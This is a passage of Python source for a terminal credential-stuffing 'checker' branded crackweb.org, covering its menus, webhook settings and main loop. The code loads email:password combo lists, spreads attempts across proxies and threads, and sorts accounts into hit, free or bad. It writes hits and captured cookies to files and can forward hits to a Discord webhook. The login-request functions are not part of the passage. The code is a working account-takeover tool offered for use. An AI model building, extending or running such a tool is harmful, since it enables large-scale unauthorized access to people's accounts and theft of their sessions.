        (f"{_PK}{BD}1{RS}", f"{_P3}Browser{RS}",  f"{_P4}Browser / GQL{RS}"),
        (f"{_PK}{BD}2{RS}", f"{_P3}iOS{RS}",       f"{_P4}iOS / Argo{RS}"),
        (f"{_PK}{BD}3{RS}", f"{_P3}Auto{RS}",      f"{_P4}Auto via proxy{RS}"),
    ]
    tools = [
        (f"{_P5}{BD}w{RS}", f"{BD}Webhook{RS}", f"{_P4}Notifs [{wh_tag}{_P4}]{RS}"),
        (f"{_P5}{BD}c{RS}", f"{BD}Config{RS}",  f"{_P4}Threads/timeout{RS}"),
        (f"{_P5}{BD}q{RS}", f"{BD}Quit{RS}",    f"{_P4}Exit program{RS}"),
    ]

    left  = _menu_box_small("CHECKERS", checkers)
    right = _menu_box_small("TOOLS", tools)

    # pad shorter side so zip works cleanly
    max_h = max(len(left), len(right))
    blank = ' ' * _SMW
    while len(left)  < max_h: left.append(blank)
    while len(right) < max_h: right.append(blank)

    # center the combined block
    term_w  = shutil.get_terminal_size((80, 24)).columns
    pair_w  = _SMW + 4 + _SMW   # left + "  " gap + right
    pad     = max(0, (term_w - pair_w) // 2)
    indent  = ' ' * pad
    gap     = '  '

    for l, r in zip(left, right):
        # strip trailing spaces from ANSI lines for clean join
        sys.stdout.write(indent + l + gap + r + '\n')
    print()

def _summary(stats, out):
    s = stats
    print(f"\r{' ' * 220}\r", end='')
    lines = [
        f"{_GR}{BD}HIT   {s.hit}{RS}",
        f"{Y}FREE  {s.free}{RS}",
        f"{R}BAD   {s.bad}{RS}",
        f"{DIM}{'─' * 30}",
        f"{DIM}{s.done} checked  ·  {s.elapsed}{RS}",
    ]
    print('\n' + _box('  RESULTS  ', lines) + '\n')
    print(f"  {DIM}output{RS}  {BD}{os.path.dirname(out['hit'])}{os.sep}{RS}")
    for k, p in out.items():
        if os.path.exists(p) and os.path.getsize(p) > 0:
            print(f"  {DIM}   {k:<8}{RS}{DIM}{os.path.basename(p)}{RS}")
    print()

def _webhook_menu():
    width = 52
    inner = width - 2
    print('\n' + _box('  WEBHOOK CONFIG  ', [
        f"{_P3}1{RS}  Enable / Disable",
        f"{_P3}2{RS}  Set URL",
        f"{_P3}3{RS}  Type  [{_WH}{_WEBHOOK_CFG['type']}{RS}]",
        f"{_P3}4{RS}  On HIT  [{(_GR+'ON'+RS) if _WEBHOOK_CFG['on_hit'] else (R+'OFF'+RS)}]",
        f"{_P3}5{RS}  On FREE [{(_GR+'ON'+RS) if _WEBHOOK_CFG['on_free'] else (R+'OFF'+RS)}]",
        f"{_P3}6{RS}  Test webhook",
        f"{_P3}0{RS}  Back",
    ]) + '\n')
    sel = input(f"  {_P}»{RS} ").strip()
    if sel == '1':
        _WEBHOOK_CFG['enabled'] = not _WEBHOOK_CFG['enabled']
        st = f"{_GR}ENABLED{RS}" if _WEBHOOK_CFG['enabled'] else f"{R}DISABLED{RS}"
        print(f"  Webhook {st}")
    elif sel == '2':
        u = input(f"  {DIM}URL  {RS}").strip()
        if u: _WEBHOOK_CFG['url'] = u; print(f"  {_GR}URL set{RS}")
    elif sel == '3':
        t = input(f"  {DIM}Type (discord/custom)  {RS}").strip().lower()
        if t in ('discord', 'custom'): _WEBHOOK_CFG['type'] = t
        if t == 'custom':
            tpl = input(f"  {DIM}Template (use {{status}} {{account}} {{detail}} {{time}})  {RS}").strip()
            if tpl: _WEBHOOK_CFG['custom_template'] = tpl
    elif sel == '4':
        _WEBHOOK_CFG['on_hit'] = not _WEBHOOK_CFG['on_hit']
    elif sel == '5':
        _WEBHOOK_CFG['on_free'] = not _WEBHOOK_CFG['on_free']
    elif sel == '6':
        print(f"  {DIM}Sending test...{RS}")
        _wh_send('HIT', 'test@example.com:TestPass123', f'Plan = Standard | Country = US | by = {TAG}')
        print(f"  {_GR}Sent (check errors above if any){RS}")

def _load_webhook_file(path):
    if not path or not os.path.exists(path): return
    try:
        with open(path, encoding='utf-8') as f:
            data = json.load(f)
        for k, v in data.items():
            if k in _WEBHOOK_CFG:
                _WEBHOOK_CFG[k] = v
        print(f"  {_GR}Webhook config loaded from {path}{RS}")
    except Exception as e:
        print(f"  {Y}Could not load webhook config: {e}{RS}")

def main():
    os.system('')
    print(_build_banner())

    if not CURL_OK:
        print(f"  {DIM}tip: pip install curl-cffi{RS}\n")

    # ── ana menü
    while True:
        print()
        _main_menu_table(wh_enabled=_WEBHOOK_CFG['enabled'])
        api_sel = input(f"\n  {_P}{BD}crackweb.org{RS} {_PK}»{RS} ").strip().lower()

        if api_sel in ('q', 'quit', 'exit'):
            print(f"\n  {_CY}crackweb.org{RS}  {DIM}goodbye.{RS}\n"); break

        if api_sel in ('w', 'webhook'):
            _webhook_menu(); print(); continue

        if api_sel in ('c', 'config'):
            # placeholder: reuse existing flow
            print(f"  {DIM}(config not yet wired — use input params below){RS}\n")
            continue

        if api_sel not in ('1', '2', '3', '02', '03', 'ios', 'browser', 'br', 'auto'):
            continue

        use_ios = (api_sel in ('2', '02', 'ios'))
        # mode 3 / auto = same as browser for now (extend if needed)
        print()

        # ── input panel
        input_lines = [
            f"{_P3}combo{RS}   path to combo file",
            f"{_P3}proxy{RS}   file or single proxy  (blank = direct)",
            f"{_P3}threads{RS} concurrency  (default 50)",
            f"{_P3}webhook{RS} .json config path     (optional)",
        ]
        print(_box('  INPUT  ', input_lines))
        print()

        combo_file = input(f"  {DIM}combo   {RS}").strip().strip('"')
        if not os.path.exists(combo_file):
            print(f"\n  {R}file not found{RS}\n"); continue

        proxy_raw  = input(f"  {DIM}proxy   {RS}").strip().strip('"')
        threads_s  = input(f"  {DIM}threads {RS}").strip()
        threads_n  = int(threads_s) if threads_s.isdigit() else 50
        wh_cfg     = input(f"  {DIM}webhook {RS}").strip().strip('"')
        print()

        if wh_cfg:
            _load_webhook_file(wh_cfg)

        proxy_components = []
        if proxy_raw:
            if os.path.exists(proxy_raw):
                with open(proxy_raw, encoding='utf-8', errors='replace') as f:
                    for ln in f:
                        ln = ln.strip()
                        if not ln or ln.startswith('#') or ln.startswith('//'): continue
                        pc = _parse_proxy(ln)
                        if pc[2]: proxy_components.append(pc)
            else:
                pc = _parse_proxy(proxy_raw)
                if pc[2]: proxy_components.append(pc)

        if not proxy_components:
            print(f"  {DIM}no proxy — direct{RS}")
            if threads_n > 5:
                threads_n = 5

        print(f"  {DIM}loading...{RS}", flush=True)

        with open(combo_file, encoding='utf-8', errors='replace') as f:
            raw_lines = [ln.strip() for ln in f if ln.strip()]

        by_country = defaultdict(list)
        skipped    = 0
        for line in raw_lines:
            parsed = _parse_combo(line)
            if parsed:
                email, pw, cc = parsed
                by_country[cc].append((email, pw))
            else:
                skipped += 1

        xx_combos = by_country.pop('XX', [])
        if xx_combos:
            if proxy_components:
                raw_px = _raw_proxy_url(*proxy_components[0])
                if use_ios:
                    async def _detect_xx():
                        return await _detect_country_ios(raw_px)
                    if sys.platform == 'win32':
                        try: asyncio.set_event_loop_policy(asyncio.WindowsSelectorEventLoopPolicy())
                        except AttributeError: pass
                    detected_cc, _, _ = asyncio.run(_detect_xx())
                else:
                    detected_cc, _, _ = _detect_country_br(raw_px)
                by_country[detected_cc].extend(xx_combos)
            else:
                by_country['US'].extend(xx_combos)

        total_combos = sum(len(v) for v in by_country.values())
        sorted_batches = sorted(by_country.items(), key=lambda x: -len(x[1]))

        if not sorted_batches:
            print(f"\r{' '*80}\r  {R}no valid combos{RS}\n"); continue

        stat_lines = [
            f"{_P3}{total_combos}{RS} combos ready",
            f"{DIM}mode: {'iOS' if use_ios else 'Browser'}{RS}",
            f"{DIM}threads: {threads_n}{RS}",
            f"{DIM}webhook: {(_GR+'ON'+RS) if _WEBHOOK_CFG['enabled'] else (DIM+'off'+RS)}",
        ]
        print(f"\r{' '*80}\r")
        print(_box('  SESSION  ', stat_lines))
        print()

        out_dir = "kozm_output"
        os.makedirs(out_dir, exist_ok=True)
        ts = datetime.now().strftime('%Y%m%d_%H%M%S')
        out = {
            'hit':     os.path.join(out_dir, f'hits_{ts}.txt'),
            'free':    os.path.join(out_dir, f'free_{ts}.txt'),
            'bad':     os.path.join(out_dir, f'bad_{ts}.txt'),
            'cookies': os.path.join(out_dir, f'cookies_{ts}.txt'),
        }

        grand = {'hit': 0, 'bad': 0, 'free': 0, 'retry': 0}

        if use_ios:
            if sys.platform == 'win32':
                try: asyncio.set_event_loop_policy(asyncio.WindowsSelectorEventLoopPolicy())
                except AttributeError: pass

            async def run_ios():
                for cc, combos in sorted_batches:
                    stats = await _run_batch_ios(cc, combos, proxy_components, threads_n, out)
                    grand['hit']   += stats.hit
                    grand['bad']   += stats.bad
                    grand['free']  += stats.free
                    grand['retry'] += stats.retry
                    _summary(stats, out)

            try:
                asyncio.run(run_ios())
            except KeyboardInterrupt:
                print(f"\n  {Y}Stopped.{RS}")
        else:
            stopped = False
            for cc, combos in sorted_batches:
                batch_stats, stopped = _run_batch_br(cc, combos, proxy_components, threads_n, out)
                grand['hit']   += batch_stats.hit
                grand['bad']   += batch_stats.bad
                grand['free']  += batch_stats.free
                grand['retry'] += batch_stats.retry
                _summary(batch_stats, out)
                if stopped: break
                time.sleep(0.5)

        # grand total if multiple batches
        if len(sorted_batches) > 1:
            print(_box('  GRAND TOTAL  ', [
                f"{_GR}{BD}HIT   {grand['hit']}{RS}",
                f"{Y}FREE  {grand['free']}{RS}",
                f"{R}BAD   {grand['bad']}{RS}",
            ]))
            print()

        input(f"\n  {DIM}Press Enter to return to menu...{RS}")
        print()


if __name__ == '__main__':
    try:
        main()
    except KeyboardInterrupt:
        print("\n  Stopped.")